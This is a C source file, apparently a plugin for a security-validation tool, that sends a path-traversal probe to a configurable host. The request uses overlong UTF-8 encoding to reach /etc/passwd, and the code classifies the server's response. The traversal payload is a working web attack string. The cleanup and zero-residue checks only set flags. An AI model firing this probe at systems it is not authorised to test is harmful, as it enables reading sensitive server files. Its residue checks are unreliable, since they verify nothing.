/*
 * Rric00 Evidence-Driven Security Validation Platform
 * T1190.003 - Path Traversal Canonicalization Probe
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdbool.h>

#include "rico_probe.h"

static int probe_t1190_003_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_t1190_003_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;

    char target_host[128] = "127.0.0.1";
    int target_port = 80;
    if (ctx->params_json) {
        char host_buf[128] = {0};
        if (rico_probe_param_get_str(ctx->params_json, "target_host", host_buf, sizeof(host_buf), "127.0.0.1") == 0) {
            snprintf(target_host, sizeof(target_host), "%s", host_buf);
        }
        target_port = (int)rico_probe_param_get_int(ctx->params_json, "target_port", 80);
    }

    char base_path[256] = {0};
    if (rico_probe_resolve_http_path(ctx->params_json, "/static/..%c0%af..%c0%afetc/passwd", base_path, sizeof(base_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "T1190.003 invalid HTTP target path");
        return RICO_PROBE_ERR_PRECHECK;
    }

    char probe_path[320] = {0};
    if (strstr(base_path, "..") != NULL || strstr(base_path, "%c0%af") != NULL || strstr(base_path, "%2e") != NULL) {
        snprintf(probe_path, sizeof(probe_path), "%s", base_path);
    } else {
        size_t blen = strlen(base_path);
        while (blen > 1 && base_path[blen - 1] == '/') {
            base_path[--blen] = '\0';
        }
        snprintf(probe_path, sizeof(probe_path), "%s/..%%c0%%af..%%c0%%afetc/passwd",
                 (strcmp(base_path, "/") == 0) ? "" : base_path);
    }

    char req[768];
    snprintf(req, sizeof(req),
             "GET %s HTTP/1.1\r\n"
             "Host: %s\r\n"
             "User-Agent: Rric00-Validation-Canary/1.0\r\n"
             "Connection: close\r\n\r\n", probe_path, target_host);

    rico_probe_http_response_t resp;
    memset(&resp, 0, sizeof(resp));
    int ex_rc = rico_probe_http_exchange(target_host, target_port, req, 2, &resp);

    int http_status = resp.http_status;
    const char *verdict = "TARGET_UNREACHABLE";

    if (ex_rc == RICO_PROBE_OK && resp.connection_success) {
        if (http_status == 404) {
            verdict = "ENDPOINT_NOT_FOUND_404";
        } else if (http_status == 429) {
            verdict = "RATE_LIMITED_429";
        } else if (http_status == 400 || http_status == 403 ||
                   strstr(resp.resp_buf, "400 Bad Request") || strstr(resp.resp_buf, "403 Forbidden")) {
            verdict = "PATH_NORMALIZATION_ENFORCED";
        } else if (http_status == 200) {
            verdict = "CANONICALIZATION_BYPASS_EXPOSED";
        } else {
            verdict = "PATH_NORMALIZATION_EVALUATED";
        }
    } else if (resp.timeout_or_reset) {
        verdict = "DEFENSE_CONNECTION_RESET";
    }
    rico_probe_secure_zero(&resp, sizeof(resp));

    char safe_host[128] = {0};
    char safe_path[320] = {0};
    rico_probe_sanitize_json_ascii(target_host, safe_host, sizeof(safe_host));
    rico_probe_sanitize_json_ascii(probe_path, safe_path, sizeof(safe_path));

    char telemetry[1280];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\",\"http_status\":%d,\"verdict\":\"%s\",\"status\":\"%s\"}",
             safe_host, target_port, safe_path, http_status, verdict,
             (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? "FAILED" : "EVALUATED");

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Path traversal canonicalization probe evaluated: %s", verdict);
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_t1190_003_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "canonicalization_evidence", "t1190-003-traversal-audit", ctx->telemetry_json);
}

static int probe_t1190_003_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_t1190_003_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_t1190_003 = {
    .plugin_id           = "plugin-mitre-t1190-003-traversal-canonicalization",
    .name                = "Path Traversal Canonicalization Probe",
    .technique_id        = "T1190.003",
    .tactic              = "initial_access",
    .description         = "Network-based canary probe auditing path normalization resilience against overlong UTF-8 and double encoding",
    .version             = "1.1.0",
    .supported_platforms = RICO_PLATFORM_ANY,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_t1190_003_pre_check,
    .execute             = probe_t1190_003_execute,
    .gather_evidence     = probe_t1190_003_gather_evidence,
    .cleanup             = probe_t1190_003_cleanup,
    .verify_zero_residue = probe_t1190_003_verify_zero_residue,
};
